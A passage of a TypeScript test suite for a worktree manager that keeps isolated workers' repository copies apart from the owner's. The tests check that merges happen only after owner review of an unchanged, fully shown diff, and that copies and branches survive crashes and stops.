    expect(() => git(repo, what, "side")).toThrow();
    // Settled in favour of what was there, so git status has nothing to list.
    writeFileSync(join(repo, "app.txt"), "own\n");
    git(repo, "add", "app.txt");
    expect(git(repo, "status", "--porcelain")).toBe("");

    const under = git(repo, "rev-parse", head);
    const refused = await approveAndMerge(mgr, "mid");
    expect(refused).toMatchObject({ merged: false, blockedBy: "dirty_base_repo" });
    expect(refused.reason).toContain(`you have a ${what} of your own`);
    expect(git(repo, "rev-parse", head)).toBe(under);

    git(repo, "commit", "-q", "--allow-empty", "-m", "settled");
    expect((await approveAndMerge(mgr, "mid")).merged).toBe(true);
  }, testLimit(30_000));

  it("names the owner's uncommitted files, up to three of them", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "named", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "new.txt"), "new\n");
    writeFileSync(join(repo, "app.txt"), "own\n");
    const one = await approveAndMerge(mgr, "named");
    expect(one).toMatchObject({ merged: false, blockedBy: "dirty_base_repo" });
    expect(one.reason).toContain("uncommitted changes of your own: app.txt. Commit or stash them");

    mkdirSync(join(repo, "notes"));
    for (const name of ["a b.txt", "ü.txt", "c.txt", "d.txt"]) {
      writeFileSync(join(repo, "notes", name), "mine\n");
    }
    const many = await approveAndMerge(mgr, "named");
    expect(many.reason).toContain(": app.txt, notes/a b.txt, notes/c.txt and 2 more. Commit or stash");
    expect(existsSync(join(repo, "new.txt"))).toBe(false);

    git(repo, "stash", "-q", "-u");
    writeFileSync(join(repo, "größe.txt"), "mine\n");
    expect((await approveAndMerge(mgr, "named")).reason).toContain(": größe.txt. Commit or stash");
    rmSync(join(repo, "größe.txt"));
    expect((await approveAndMerge(mgr, "named")).merged).toBe(true);
  }, testLimit(30_000));

  it("merges a submodule's new commit, but not one that only the copy has", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const allowFiles = ["-c", "protocol.file.allow=always"];
    const library = join(repo, "..", "library");
    mkdirSync(library);
    git(library, "init", "-q", "-b", "main");
    git(library, "config", "user.name", "L");
    git(library, "config", "user.email", "l@local");
    writeFileSync(join(library, "lib.txt"), "v1\n");
    commitAll(library, "v1");
    git(repo, ...allowFiles, "submodule", "add", "-q", library, "libs/sub");
    commitAll(repo, "use the library");
    writeFileSync(join(library, "lib.txt"), "v2\n");
    const published = commitAll(library, "v2");

    const bump = await mgr.createWorktree({ missionId: "bump", repoPath: repo });
    git(bump.worktreePath, ...allowFiles, "submodule", "update", "--init", "-q");
    const sub = join(bump.worktreePath, "libs", "sub");
    git(sub, ...allowFiles, "fetch", "-q", "origin");
    git(sub, "checkout", "-q", published);

    // On top of it, a commit of the worker's that it never pushed.
    git(sub, "config", "user.name", "W");
    git(sub, "config", "user.email", "w@local");
    writeFileSync(join(sub, "lib.txt"), "only here\n");
    const unfinished = await mgr.inspectWorktreeDiff("bump");
    expect(unfinished).toMatchObject({ truncated: true, unreadableFiles: ["libs/sub"] });
    const local = commitAll(sub, "not pushed");
    const refused = await approveAndMerge(mgr, "bump");
    expect(refused).toMatchObject({ merged: false, blockedBy: "incomplete_copy" });
    expect(refused.reason).toMatch(/libs\/sub/);
    expect(refused.reason).toMatch(/pushed first/);

    // Pushed: the same commit number can be merged now, with no other change to the copy.
    git(sub, "push", "-q", "origin", `${local}:refs/heads/from-worker`);
    const diff = await mgr.inspectWorktreeDiff("bump");
    expect(diff).toMatchObject({ truncated: false, unreadableFiles: [], changedFiles: ["libs/sub"] });
    expect(diff.unifiedDiff).toContain(`+Subproject commit ${local}`);
    expect(await approveAndMerge(mgr, "bump")).toMatchObject({ merged: true, cleanedUp: true });
    expect(git(repo, "ls-tree", "HEAD", "libs/sub")).toContain(local);
    git(repo, ...allowFiles, "submodule", "update", "-q");

    // A copy that never checked the submodule out has nothing of it to lose.
    const unopened = await mgr.createWorktree({ missionId: "unopened", repoPath: repo });
    git(unopened.worktreePath, "update-index", "--cacheinfo", `160000,${published},libs/sub`);
    git(unopened.worktreePath, "commit", "-qm", "back to v2");
    expect((await approveAndMerge(mgr, "unopened")).merged).toBe(true);
    expect(git(repo, "ls-tree", "HEAD", "libs/sub")).toContain(published);
  }, testLimit(60_000));

  it("lists a copy with more file names than fit in 8 MB", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "many", repoPath: repo });
    const blob = git(wt.worktreePath, "rev-parse", "HEAD:app.txt");
    const count = 40_000;
    const names = Array.from(
      { length: count },
      (_, i) => `node_modules/${"package-".repeat(16)}${Math.floor(i / 100)}/file-${i}.js`,
    );
    // Entries without files on disk, as in a sparse checkout, which spares writing them all.
    git(wt.worktreePath, "config", "core.sparseCheckout", "true");
    const feed = (args: string[], input: string): void => {
      execFileSync("git", args, { cwd: wt.worktreePath, input });
    };
    feed(["update-index", "--index-info"], names.map((n) => `100644 ${blob}\t${n}\n`).join(""));
    feed(["update-index", "--skip-worktree", "-z", "--stdin"], names.join("\0"));
    const diff = await mgr.inspectWorktreeDiff("many");
    expect(diff.changedFiles).toHaveLength(count);
    expect(diff.truncated).toBe(true);
    expect(diff.stat).toContain(`${count} files changed`);
    expect(diff.stat.length).toBeLessThan(100_000);
  }, testLimit(60_000));
});

describe("a worker that left its own branch", () => {
  const ways: Array<[string, string | null, (copy: string) => void]> = [
    ["switched", "fix/login", (copy) => git(copy, "checkout", "-q", "-b", "fix/login")],
    ["detached", null, (copy) => git(copy, "checkout", "-q", "--detach")],
    ["renamed", "better-name", (copy) => git(copy, "branch", "-m", "better-name")],
  ];
  for (const [way, actualBranch, leave] of ways) {
    it(`${way}: refuses, keeps the copy, and merges what was shown when told to`, async () => {
      const { repo, manager } = await makeRig();
      const mgr = manager();
      const wt = await mgr.createWorktree({ missionId: way, repoPath: repo });
      leave(wt.worktreePath);
      writeFileSync(join(wt.worktreePath, "fix.txt"), "the fix\n");
      commitAll(wt.worktreePath, "the fix");
      writeFileSync(join(wt.worktreePath, "more.txt"), "not committed\n");

      const diff = await mgr.inspectWorktreeDiff(way);
      expect(diff).toMatchObject({
        onOwnBranch: false,
        actualBranch,
        unshownCommits: 0,
        changedFiles: ["fix.txt", "more.txt"],
      });
      const before = git(repo, "rev-parse", "HEAD");
      const refused = await approveAndMerge(mgr, way);
      expect(refused).toMatchObject({ ok: false, merged: false, blockedBy: "worker_left_branch" });
      expect(git(repo, "rev-parse", "HEAD")).toBe(before);
      expect(existsSync(join(wt.worktreePath, "fix.txt"))).toBe(true);

      const merged = await approveAndMerge(mgr, way, { mergeInspectedCommit: true });
      expect(merged).toMatchObject({ merged: true, cleanedUp: true });
      expect(git(repo, "rev-parse", "HEAD")).not.toBe(before);
      expect(readFileSync(join(repo, "fix.txt"), "utf8")).toBe("the fix\n");
      expect(readFileSync(join(repo, "more.txt"), "utf8")).toBe("not committed\n");
      expect(existsSync(wt.worktreePath)).toBe(false);
      const branches = git(repo, "branch", "--format=%(refname:short)").split("\n").sort();
      expect(branches).toEqual(actualBranch ? [actualBranch, "main"].sort() : ["main"]);
    }, testLimit(30_000));
  }

  it("keeps the worker's own branch when it holds commits nobody was shown", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "two", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "first.txt"), "first\n");
    const first = commitAll(wt.worktreePath, "first try");
    git(wt.worktreePath, "checkout", "-q", "-b", "second", "main");
    writeFileSync(join(wt.worktreePath, "second.txt"), "second\n");

    const diff = await mgr.inspectWorktreeDiff("two");
    expect(diff).toMatchObject({ unshownCommits: 1, changedFiles: ["second.txt"] });
    const merged = await approveAndMerge(mgr, "two", { mergeInspectedCommit: true });
    expect(merged).toMatchObject({ merged: true, cleanedUp: true });
    expect(merged.keptReason).toContain("astra/mission-two");
    expect(git(repo, "rev-parse", "astra/mission-two")).toBe(first);
    expect(existsSync(join(repo, "first.txt"))).toBe(false);
  }, testLimit(30_000));
});

describe("commits a worker made on no branch", () => {
  it("names them, and keeps the copy that alone holds them", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "loose", repoPath: repo });
    const copy = wt.worktreePath;
    git(copy, "checkout", "-q", "--detach");
    writeFileSync(join(copy, "tried.txt"), "tried\n");
    const tried = commitAll(copy, "tried");
    // On it, that is simply what is shown.
    expect((await mgr.inspectWorktreeDiff("loose")).looseCommits).toEqual([]);
    git(copy, "checkout", "-q", "astra/mission-loose");
    writeFileSync(join(copy, "own.txt"), "own\n");
    const diff = await mgr.inspectWorktreeDiff("loose");
    expect(diff).toMatchObject({ changedFiles: ["own.txt"], looseCommits: [tried] });

    const merged = await approveAndMerge(mgr, "loose");
    expect(merged).toMatchObject({ merged: true, cleanedUp: false });
    expect(merged.keptReason).toContain(tried.slice(0, 12));
    expect(readFileSync(join(repo, "own.txt"), "utf8")).toBe("own\n");
    expect(git(copy, "cat-file", "-t", tried)).toBe("commit");
    const again = await approveAndMerge(mgr, "loose");
    expect(again.blockedBy).toBe("nothing_to_merge");
    expect(again.reason).not.toContain("You can discard it.");

    // Once a branch of the owner's holds them, nothing speaks against tidying up.
    git(repo, "branch", "keep-this", tried);
    expect((await mgr.inspectWorktreeDiff("loose")).looseCommits).toEqual([]);
    writeFileSync(join(copy, "more.txt"), "more\n");
    expect(await approveAndMerge(mgr, "loose")).toMatchObject({ merged: true, cleanedUp: true });
  }, testLimit(30_000));

  it("does not count what the worker replaced or took over itself", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "tidy", repoPath: repo });
    const copy = wt.worktreePath;
    const step = (name: string): string => {
      writeFileSync(join(copy, name), `${name}\n`);
      return commitAll(copy, name);
    };
    const first = step("one.txt");
    git(copy, "commit", "-q", "--amend", "-m", "one, better");
    step("dropped.txt");
    git(copy, "reset", "-q", "--hard", "HEAD~1");
    step("two.txt");
    git(copy, "rebase", "-q", "--force-rebase", wt.baseCommit);
    // Looked at an old state, and tried something without a branch that was then merged.
    git(copy, "checkout", "-q", first);
    git(copy, "checkout", "-q", "astra/mission-tidy");
    git(copy, "checkout", "-q", "--detach");
    const tried = step("tried.txt");
    git(copy, "checkout", "-q", "astra/mission-tidy");
    git(copy, "merge", "-q", tried);
    const { looseCommits } = await mgr.inspectWorktreeDiff("tidy");
    // The one replaced by amending was looked at again without a branch, so it is named.
    expect(looseCommits).toEqual([first]);
    git(repo, "branch", "old-state", first);
    expect((await mgr.inspectWorktreeDiff("tidy")).looseCommits).toEqual([]);
    expect(await approveAndMerge(mgr, "tidy")).toMatchObject({ merged: true, cleanedUp: true });
  }, testLimit(30_000));
});

describe("a copy that changes under a merge or a listing", () => {
  it("does not read an unchanged copy again, and misses no change", async () => {
    const { repo, manager } = await makeRig();
    let diffs = 0;
    const mgr = manager(
      hookedGit((stage, args) => {
        if (stage === "before" && args.includes("diff-tree") && args.includes("--raw")) diffs += 1;
      }),
    );
    const wt = await mgr.createWorktree({ missionId: "again", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    writeFileSync(at("new.txt"), "AAAA\n");
    mkdirSync(at("out"));
    writeFileSync(join(at("out"), "report.txt"), "ignored\n");
    const first = await mgr.inspectWorktreeDiff("again");
    for (let i = 0; i < 3; i += 1) {
      expect(await mgr.inspectWorktreeDiff("again")).toEqual(first);
    }
    expect(diffs).toBe(1);

    const steps: Array<[string, () => void, Partial<WorktreeDiffPreview>, string]> = [
      ["same size", () => writeFileSync(at("new.txt"), "BBBB\n"), {}, "+BBBB"],
      ["another file", () => writeFileSync(at("b.txt"), "b\n"), {}, "b/b.txt"],
      [
        "an ignored file the worker adds after all",
        () => git(wt.worktreePath, "add", "-f", "out/report.txt"),
        { ignoredPaths: [], changedFiles: ["b.txt", "new.txt", "out/report.txt"] },
        "+ignored",
      ],
      [
        "a commit",
        () => commitAll(wt.worktreePath, "all of it"),
        { committedCount: 1 },
        "+BBBB",
      ],
      [
        "part of it merged by hand",
        () => {
          git(repo, "merge", "-q", "astra/mission-again");
          rmSync(at("b.txt"));
        },
        { committedCount: 0, changedFiles: ["b.txt"] },
        "deleted file",
      ],
    ];
    let digest = first.diffDigest;
    for (const [what, change, expected, text] of steps) {
      change();
      const now = await mgr.inspectWorktreeDiff("again");
      expect(now, what).toMatchObject(expected);
      expect(now.unifiedDiff, what).toContain(text);
      expect(now.diffDigest, what).not.toBe(digest);
      digest = now.diffDigest;
    }

    // Two are kept beside the copy, the index of the last look and the one it was made with.
    expect(readdirSync(join(wt.worktreePath, ".."))).toHaveLength(3);
    await mgr.cleanupWorktree("again");
    expect(readdirSync(join(wt.worktreePath, ".."))).toEqual([]);
  }, testLimit(30_000));

  it("does one merge at a time, so a second click finds the first one done", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    for (const id of ["twice", "beside"]) {
      const wt = await mgr.createWorktree({ missionId: id, repoPath: repo });
      writeFileSync(join(wt.worktreePath, `${id}.txt`), "x\n");
    }
    const approve = (id: string): ReturnType<typeof mgr.issuePcOnlyMergeApproval> =>
      mgr.issuePcOnlyMergeApproval(id, { channel: "pc_local_console" });
    const tokens = [await approve("twice"), await approve("twice"), await approve("beside")];
    const results = await Promise.all(
      tokens.map((token) => mgr.mergeWorktreeIntoBase(token.missionId, { approvalToken: token })),
    );
    expect(results.map((r) => r.merged)).toEqual([true, false, true]);
    expect(results[1]?.blockedBy).toBe("unknown_worktree");
    expect(git(repo, "ls-files")).toMatch(/beside\.txt[^]*twice\.txt/);
  }, testLimit(30_000));

  it("keeps a copy something was written to during the merge, and shows only that next time", async () => {
    const { repo, manager } = await makeRig();
    let late: (() => void) | null = null;
    const mgr = manager(
      hookedGit((stage, args) => {
        if (stage === "before" && args.includes("merge") && args.includes("--no-squash")) late?.();
      }),
    );
    const wt = await mgr.createWorktree({ missionId: "late", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "shown.txt"), "shown\n");
    late = () => writeFileSync(join(wt.worktreePath, "late.txt"), "late\n");

    const merged = await approveAndMerge(mgr, "late");
    expect(merged).toMatchObject({ merged: true, cleanedUp: false });
    expect(merged.keptReason).toMatch(/kept/);
    expect(existsSync(join(repo, "shown.txt"))).toBe(true);
    expect(existsSync(join(repo, "late.txt"))).toBe(false);
    late = null;
    expect((await mgr.inspectWorktreeDiff("late")).changedFiles).toEqual(["late.txt"]);
    expect((await approveAndMerge(mgr, "late")).cleanedUp).toBe(true);
    expect(readFileSync(join(repo, "late.txt"), "utf8")).toBe("late\n");
  }, testLimit(30_000));

  it("keeps the branch a worker was started from when a listing runs meanwhile", async () => {
    const { repo, manager } = await makeRig();
    git(repo, "branch", "dev");
    let midway: (() => Promise<void>) | null = null;
    const mgr = manager(
      hookedGit(async (stage, args) => {
        if (stage === "after" && args[0] === "worktree" && args[1] === "add") await midway?.();
      }),
    );
    midway = async () => {
      // The folder is there, the record is not.
      expect(git(repo, "worktree", "list")).toContain("astra/mission-raced");
      expect(await mgr.discoverOrphanedWorktrees()).toEqual([]);
      await expect(mgr.createWorktree({ missionId: "raced", repoPath: repo })).rejects.toThrow(
        /already exists/,
      );
    };
    await mgr.createWorktree({ missionId: "raced", repoPath: repo, baseRef: "dev" });
    midway = null;
    expect(mgr.getWorktree("raced")?.baseBranch).toBe("dev");
    await mgr.discoverOrphanedWorktrees();
    expect(mgr.getWorktree("raced")?.baseBranch).toBe("dev");

    // Nor may what was saved for a mission replace the copy it has now.
    const live = mgr.getWorktree("raced");
    if (!live) throw new Error("Expected the live copy");
    expect(await mgr.restoreWorktree({ ...live, baseBranch: "main" })).toBe(true);
    expect(mgr.getWorktree("raced")?.baseBranch).toBe("dev");
  }, testLimit(30_000));

  it("finds a crash leftover with the branch it was started from, whatever became of its own", async () => {
    const { repo, copies, manager } = await makeRig();
    git(repo, "checkout", "-q", "-b", "dev");
    writeFileSync(join(repo, "dev-only.txt"), "dev\n");
    const devHead = commitAll(repo, "dev work");
    const first = manager();
    const plain = await first.createWorktree({ missionId: "plain", repoPath: repo });
    writeFileSync(join(plain.worktreePath, "work.txt"), "work\n");
    const renamed = await first.createWorktree({ missionId: "renamed-1", repoPath: repo });
    git(renamed.worktreePath, "branch", "-m", "astra/mission-somebody-else");
    const old = await first.createWorktree({ missionId: "from-older-version", repoPath: repo });
    const forgetStart = (copy: string): void => {
      rmSync(join(git(copy, "rev-parse", "--absolute-git-dir"), "astra-mission-start.json"));
    };
    forgetStart(old.worktreePath);
    utimesSync(join(old.worktreePath, ".git"), new Date(0), new Date(0));
    // Without the note and new: another instance of the app is still making it.
    const made = await first.createWorktree({ missionId: "being-made", repoPath: repo });
    forgetStart(made.worktreePath);
    // A look a crash cut short leaves a folder that goes after a while; a fresh one is in use.
    const view = join(copies, "git-worktrees", ".view-old");
    mkdirSync(view);
    utimesSync(view, new Date(0), new Date(0));
    const inUse = join(copies, "git-worktrees", ".view-new");
    mkdirSync(inUse);

    git(repo, "checkout", "-q", "main");
    const restarted = manager();
    const found = await restarted.discoverOrphanedWorktrees();
    expect(found.map((wt) => wt.missionId).sort()).toEqual([
      "from-older-version",
      "plain",
      "renamed-1",
    ]);
    expect(restarted.getWorktree("plain")).toMatchObject({
      baseBranch: "dev",
      baseCommit: devHead,
      createdAt: plain.createdAt,
    });
    expect(restarted.getWorktree("renamed-1")?.baseBranch).toBe("dev");
    // Without the note, the branch the repository is on is the best guess there is.
    expect(restarted.getWorktree("from-older-version")?.baseBranch).toBe("main");
    expect((await restarted.inspectWorktreeDiff("plain")).changedFiles).toEqual(["work.txt"]);
    expect(existsSync(view)).toBe(false);
    expect(existsSync(inUse)).toBe(true);
  }, testLimit(30_000));
});

describe("a copy started from one of several folders of a project", () => {
  it("is found again after a crash with the folder it was started from, and merged there", async () => {
    const { repo, copies, manager } = await makeRig();
    const linked = join(repo, "..", "feature folder");
    git(repo, "worktree", "add", "-q", "-b", "feature", linked);
    const wt = await manager().createWorktree({ missionId: "linked", repoPath: linked });
    writeFileSync(join(wt.worktreePath, "new.txt"), "new\n");
    const other = await manager().createWorktree({ missionId: "other", repoPath: repo });

    const restarted = manager();
    await restarted.discoverOrphanedWorktrees();
    expect(restarted.getWorktree("linked")).toMatchObject({
      repoRoot: wt.repoRoot,
      baseBranch: "feature",
    });
    expect(restarted.getWorktree("other")?.repoRoot).toBe(other.repoRoot);
    expect((await approveAndMerge(restarted, "linked")).merged).toBe(true);
    expect(existsSync(join(linked, "new.txt"))).toBe(true);
    expect(existsSync(join(repo, "new.txt"))).toBe(false);

    // The note lies where a worker can write, so it may name no folder that is not the owner's
    // of this very project; one that is gone is no use either.
    const stranger = join(copies, "..", "stranger");
    mkdirSync(stranger);
    git(stranger, "init", "-q", "-b", "main");
    const note = join(git(other.worktreePath, "rev-parse", "--absolute-git-dir"), "astra-mission-start.json");
    const honest = JSON.parse(readFileSync(note, "utf8")) as Record<string, unknown>;
    const third = await manager().createWorktree({ missionId: "third", repoPath: repo });
    for (const repoRoot of [stranger, third.worktreePath, join(copies, "gone"), "", 7]) {
      writeFileSync(note, JSON.stringify({ ...honest, repoRoot }));
      const next = manager();
      await next.discoverOrphanedWorktrees();
      expect(next.getWorktree("other")?.repoRoot, String(repoRoot)).toBe(other.repoRoot);
    }
  }, testLimit(30_000));
});

interface AppRun {
  missions: MissionControl;
  safety: MissionSafetyState;
  panel: ReturnType<typeof createSubWorkerCowHandlers>;
}

interface MissionsRig extends AppRun {
  repo: string;
  /** The app as it is after a crash and a restart: nothing kept but what is on disk. */
  restarted(): Promise<AppRun>;
  rpc(method: string, params: Record<string, unknown>): Promise<unknown>;
  start(id: string, script: string): Promise<string>;
}

/** A command for `node -e` that writes files, says it is up, and may then stay. */
function script(files: Record<string, string>, stayMs = 0): string {
  const body = Object.entries({ ...files, up: "" })
    .map(([name, text]) => `f.writeFileSync('${name}','${text}');`)
    .join("");
  return `node -e "const f=require('fs');${body}setTimeout(()=>{},${stayMs})"`;
}

describe("a worker's copy and the worker", () => {
  async function makeMissions(): Promise<MissionsRig> {
    const { repo, copies } = await makeRig();
    writeFileSync(join(repo, ".gitignore"), "out/\nup\n");
    commitAll(repo, "ignore the marker");
    const { missions, safety, panel, config } = await runApp(repo, copies);
    return {
      repo,
      missions,
      safety,
      panel,
      restarted: () => runApp(repo, copies),
      rpc: async (method, params) => {
        const handlers = createOrchestrationRpcHandlers(
          { config, getMissions: () => missions } as unknown as Parameters<
            typeof createOrchestrationRpcHandlers
          >[0],
          () => undefined,
        ) as Record<string, (input: Record<string, unknown>) => unknown>;
        return handlers[method]?.(params);
      },
      start: async (id, command) => {
        missions.start(id, command, { missionId: id, isolateWorktree: true, mutating: true });
        await waitFor(() => {
          const path = missions.get(id)?.worktree?.worktreePath;
          expect(existsSync(join(path ?? "", "up"))).toBe(true);
        });
        return missions.get(id)?.worktree?.worktreePath ?? "";
      },
    };
  }

  async function runApp(repo: string, copies: string): Promise<AppRun & { config: ConfigStore }> {
    const workspace = new IsolatedWorkspaceManager({
      runtimeDir: copies,
      workspaceDir: repo,
      preservePendingWorktreesOnDispose: true,
    });
    const safety: MissionSafetyState = { handsOff: false };
    const missions = new MissionControl(repo, () => undefined, {
      isolatedWorkspace: workspace,
      preserveUnmergedWorktreesOnStop: true,
      getSafetyState: () => safety,
    });
    const config = new ConfigStore(join(copies, "config.json"));
    await config.load();
    return {
      missions,
      safety,
      config,
      panel: createSubWorkerCowHandlers({
        config,
        isLocked: () => false,
        getWorkspaceDir: () => repo,
        getMissions: () => missions,
      }),
    };
  }

  it("refuses to merge while the worker runs, and merges once it is done", async () => {
    const { repo, missions, panel, start } = await makeMissions();
    const copy = await start("busy", script({ "part1.txt": "1" }, 60_000));
    const view = (await panel.getSnapshot()).isolatedWorktrees?.[0];
    if (!view) throw new Error("Expected the running worker in the panel");
    expect(view.running).toBe(true);
    const click = {
      missionId: "busy",
      expectedDiffDigest: view.diffDigest,
      ownerConfirmed: true,
    };
    expect(await panel.mergeIsolatedWorktree(click)).toMatchObject({
      ok: false,
      code: "WORKER_RUNNING",
      message: expect.stringMatching(/still running/) as string,
    });
    await expect(
      missions.issueMergeApproval("busy", { channel: "pc_local_console" }),
    ).rejects.toThrow(/still running/);
    expect((await missions.mergeWorktree("busy", {})).blockedBy).toBe("worker_running");

    missions.stop("busy");
    expect((await missions.waitForMission("busy"))?.state).toBe("stopped");
    expect(existsSync(join(copy, "part1.txt"))).toBe(true);
    const after = (await panel.getSnapshot()).isolatedWorktrees?.[0];
    expect(after).toMatchObject({ running: false, changedFiles: ["part1.txt"] });
    expect(await panel.mergeIsolatedWorktree(click)).toMatchObject({ ok: true, code: "MERGED" });
    expect(readFileSync(join(repo, "part1.txt"), "utf8")).toBe("1");
  }, testLimit(30_000));

  it("Hands off and closing the app keep every copy; only an unwanted empty one goes", async () => {
    const { repo, missions, safety, start } = await makeMissions();
    const finished = await start("finished", script({ "done.txt": "done" }));
    await missions.waitForMission("finished");
    const running = await start("running", script({ "half.txt": "half" }, 60_000));

    safety.handsOff = true;
    await missions.stopAll();
    await missions.handleHandsOff();
    expect(missions.running).toBe(0);
    expect(missions.get("running")?.state).toBe("stopped");
    expect(readFileSync(join(finished, "done.txt"), "utf8")).toBe("done");
    expect(readFileSync(join(running, "half.txt"), "utf8")).toBe("half");
    expect(git(repo, "branch", "--list", "astra/mission-*").split("\n")).toHaveLength(2);

    // Closing the app with a worker at it.
    safety.handsOff = false;
    const atQuit = await start("at-quit", script({ "quit.txt": "quit" }, 60_000));
    const ignoredOnly = await start("ignored-only", script({}, 60_000));
    await missions.stopAll();
    expect(existsSync(join(atQuit, "quit.txt"))).toBe(true);
    expect(existsSync(join(ignoredOnly, "up"))).toBe(true);

    // Stopped before it wrote anything at all: there is nothing to keep.
    missions.start("empty", script({}, 60_000), {
      missionId: "empty",
      isolateWorktree: true,
      mutating: true,
    });
    missions.stop("empty");
    await missions.waitForMission("empty");
    expect((await missions.listActiveWorktrees()).map((wt) => wt.missionId).sort()).toEqual([
      "at-quit",
      "finished",
      "ignored-only",
      "running",
    ]);
  }, testLimit(60_000));

  it("discarding on purpose still deletes the copy and its branch, stopping the worker first", async () => {
    const { repo, missions, panel, start } = await makeMissions();
    const running = await start("unwanted", script({ "x.txt": "x" }, 60_000));
    const other = await start("wanted", script({ "y.txt": "y" }));
    await missions.waitForMission("wanted");
    expect(await panel.cleanupIsolatedWorktree("unwanted")).toMatchObject({
      ok: true,
      code: "CLEANED",
    });
    expect(missions.get("unwanted")?.state).toBe("stopped");
    expect(existsSync(running)).toBe(false);
    expect(existsSync(join(other, "y.txt"))).toBe(true);
    expect(git(repo, "branch", "--list", "astra/mission-*").trim()).toMatch(
      /^\+? ?astra\/mission-wanted$/,
    );
  }, testLimit(30_000));

  it("the panel's merge counts only for what the panel showed", async () => {
    const { repo, missions, panel, start } = await makeMissions();
    const copy = await start("shown", script({ "a.txt": "a" }));
    await missions.waitForMission("shown");
    const look = async (): Promise<{ missionId: string; expectedDiffDigest: string; ownerConfirmed: true }> => {
      const view = (await panel.getSnapshot()).isolatedWorktrees?.[0];
      return {
        missionId: "shown",
        expectedDiffDigest: view?.diffDigest ?? "",
        ownerConfirmed: true,
      };
    };

    // Changed in the moment between the first check and the approval.
    const issue = missions.issueMergeApproval.bind(missions);
    missions.issueMergeApproval = async (id, options) => {
      writeFileSync(join(copy, "a.txt"), "swapped");
      return issue(id, options);
    };
    expect(await panel.mergeIsolatedWorktree(await look())).toMatchObject({ code: "DIFF_CHANGED" });
    missions.issueMergeApproval = issue;
    expect(existsSync(join(repo, "a.txt"))).toBe(false);

    // Too long to have been shown: not approved by a click.
    writeFileSync(join(copy, "long.txt"), "line\n".repeat(80_000));
    expect(await panel.mergeIsolatedWorktree(await look())).toMatchObject({
      ok: false,
      code: "DIFF_TRUNCATED",
      message: expect.stringMatching(/not shown in full: long\.txt/) as string,
    });

    // Left its branch: refused, then merged with the owner's word for it.
    git(copy, "checkout", "-q", "--detach");
    const click = await look();
    expect(await panel.mergeIsolatedWorktree(click)).toMatchObject({ code: "WORKER_LEFT_BRANCH" });
    const told = { ...click, mergeInspectedCommit: true };
    expect(await panel.mergeIsolatedWorktree(told)).toMatchObject({ code: "DIFF_TRUNCATED" });
    expect(
      await panel.mergeIsolatedWorktree({ ...told, mergeNotShownInFull: true }),
    ).toMatchObject({ ok: true, code: "MERGED" });
    expect(readFileSync(join(repo, "a.txt"), "utf8")).toBe("swapped");
    expect(existsSync(join(repo, "long.txt"))).toBe(true);
  }, testLimit(30_000));

  it("a script merging over the daemon's own interface gets the same answers", async () => {
    const { repo, missions, rpc, start } = await makeMissions();
    const copy = await start("scripted", script({ "s.txt": "s" }, 60_000));
    const look = async (): Promise<Record<string, unknown>> => {
      const { preview } = (await rpc("mission.isolatedWorker.diff", { missionId: "scripted" })) as {
        preview: { diffDigest: string };
      };
      return {
        missionId: "scripted",
        expectedDiffDigest: preview.diffDigest,
        ownerConfirmed: true,
      };
    };
    const merge = "mission.isolatedWorker.merge";
    expect(await rpc(merge, await look())).toMatchObject({ blockedBy: "worker_running" });
    missions.stop("scripted");
    await missions.waitForMission("scripted");

    const before = await look();
    writeFileSync(join(copy, "s.txt"), "t");
    expect(await rpc(merge, before)).toMatchObject({ merged: false, blockedBy: "diff_changed" });
    git(copy, "checkout", "-q", "--detach");
    const now = await look();
    expect(await rpc(merge, now)).toMatchObject({ blockedBy: "worker_left_branch" });
    expect(await rpc(merge, { ...now, mergeInspectedCommit: "yes" })).toMatchObject({
      blockedBy: "worker_left_branch",
    });
    expect(existsSync(join(repo, "s.txt"))).toBe(false);
    expect(await rpc(merge, { ...now, mergeInspectedCommit: true })).toMatchObject({ merged: true });
    expect(readFileSync(join(repo, "s.txt"), "utf8")).toBe("t");
  }, testLimit(30_000));

  it("knows a worker that a crash of the app cut loose, and stops it only when asked", async () => {
    const rig = await makeMissions();
    const copy = await rig.start("loose", script({ "half.txt": "half" }, 60_000));
    const unwanted = await rig.start("unwanted-loose", script({ "x.txt": "x" }, 60_000));
    const done = await rig.start("done", script({ "done.txt": "done" }));
    await rig.missions.waitForMission("done");

    // The next run of the app knows nothing but what is on disk.
    const next = await rig.restarted();
    const views = async (): Promise<Map<string, IsolatedWorkerWorktreeView>> =>
      new Map(
        ((await next.panel.getSnapshot()).isolatedWorktrees ?? []).map((v) => [v.missionId, v]),
      );
    await waitFor(async () => expect((await views()).get("loose")?.running).toBe(true));
    const seen = await views();
    expect(seen.get("done")).toMatchObject({ running: false, changedFiles: ["done.txt"] });
    expect(seen.get("done")?.workerUnknown).toBeUndefined();
    const merge = async (id: string): Promise<unknown> =>
      next.panel.mergeIsolatedWorktree({
        missionId: id,
        expectedDiffDigest: seen.get(id)?.diffDigest ?? "",
        ownerConfirmed: true,
      });
    expect(await merge("loose")).toMatchObject({ ok: false, code: "WORKER_RUNNING" });
    expect((await next.missions.mergeWorktree("loose", {})).blockedBy).toBe("worker_running");
    expect(await merge("done")).toMatchObject({ ok: true, code: "MERGED" });
    expect(existsSync(done)).toBe(false);
    expect(rig.missions.get("loose")?.state).toBe("running");

    // Discarding stops the one worker, Hands off the other, and only discarding deletes.
    expect(await next.panel.cleanupIsolatedWorktree("unwanted-loose")).toMatchObject({ ok: true });
    expect(existsSync(unwanted)).toBe(false);
    expect(rig.missions.get("loose")?.state).toBe("running");
    await next.missions.handleHandsOff();
    expect((await rig.missions.waitForMission("loose"))?.state).toBe("failed");
    expect((await views()).get("loose")?.running).toBe(false);
    expect(readFileSync(join(copy, "half.txt"), "utf8")).toBe("half");
    expect(await merge("loose")).toMatchObject({ ok: true, code: "MERGED" });
